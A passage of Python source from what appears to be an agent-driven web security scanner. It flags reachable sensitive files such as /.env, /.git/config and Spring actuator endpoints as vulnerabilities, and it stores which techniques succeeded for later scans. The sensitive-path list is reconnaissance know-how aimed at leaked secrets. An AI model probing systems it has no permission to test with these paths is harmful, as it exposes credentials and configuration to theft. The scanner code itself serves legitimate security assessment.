            # Register critical discoveries as vulnerabilities straight away
            if d["path"] in ("/.env", "/.git/config") and d["status"] == 200:
                await state.add_issue({
                    "vulnType": "Sensitive File Exposure",
                    "severity": "critical",
                    "endpoint": d["path"],
                    "method": "GET",
                    "payload": f"Direct request to {d['path']}",
                    "proof": f"Sensitive file reachable (HTTP {d['status']}, {d['size']} bytes)",
                    "cwe": "CWE-538",
                })
            elif d["path"] in ("/api/swagger.json", "/api/openapi.json", "/api/docs") and d["status"] == 200:
                await state.post_finding("SurfaceDiscovery", "tech_detail", {
                    "type": "api_docs", "path": d["path"]
                }, assessment_id)
            elif d["path"] in ("/actuator/env", "/actuator") and d["status"] == 200:
                await state.add_issue({
                    "vulnType": "Actuator Exposure",
                    "severity": "high",
                    "endpoint": d["path"],
                    "method": "GET",
                    "payload": f"Direct request to {d['path']}",
                    "proof": f"Spring Actuator endpoint publicly accessible (HTTP {d['status']})",
                    "cwe": "CWE-200",
                })

        await broadcast_event(assessment_id, "agent_thought", {
            "thought": f"Surface discovery located {len(interesting)} reachable hidden paths"
        }, time.time() * 1000)


async def _save_method_memory(assessment_id: str, state: "AssessmentContext", target_url: str):
    """Write technique effectiveness data to the persistent knowledge store for recall in future scans."""
    if not state.method_outcomes:
        return

    try:
        # Separate successful and unsuccessful techniques for the summary
        successful = [t for t in state.method_outcomes if t["success"]]
        failed = [t for t in state.method_outcomes if not t["success"]]

        tech_summary = {
            "scan_id": assessment_id,
            "target": target_url,
            "tech_stack": {},  # Filled from the exposure map when available
            "successful_techniques": [
                {"technique": t["technique"], "target_type": t["target_type"], "details": t["details"]}
                for t in successful[:20]
            ],
            "failed_techniques": [
                {"technique": t["technique"], "target_type": t["target_type"]}
                for t in failed[:10]
            ],
        }

        await broadcast_event(assessment_id, "technique_learned", {
            "successful_count": len(successful),
            "failed_count": len(failed),
            "top_techniques": [t["technique"] for t in successful[:5]],
        }, time.time() * 1000)

        # Persist to the cross-session knowledge store
        await knowledge_store.save_assessment_findings(target_url, {
            "scan_id": assessment_id,
            "date": datetime.utcnow().isoformat(),
            "technique_memory": tech_summary,
            "vulns": [dict(v) for v in state.validated_issues],
            "clean": [],
        })

    except Exception as e:
        print(f"[method-memory-error] {e}")
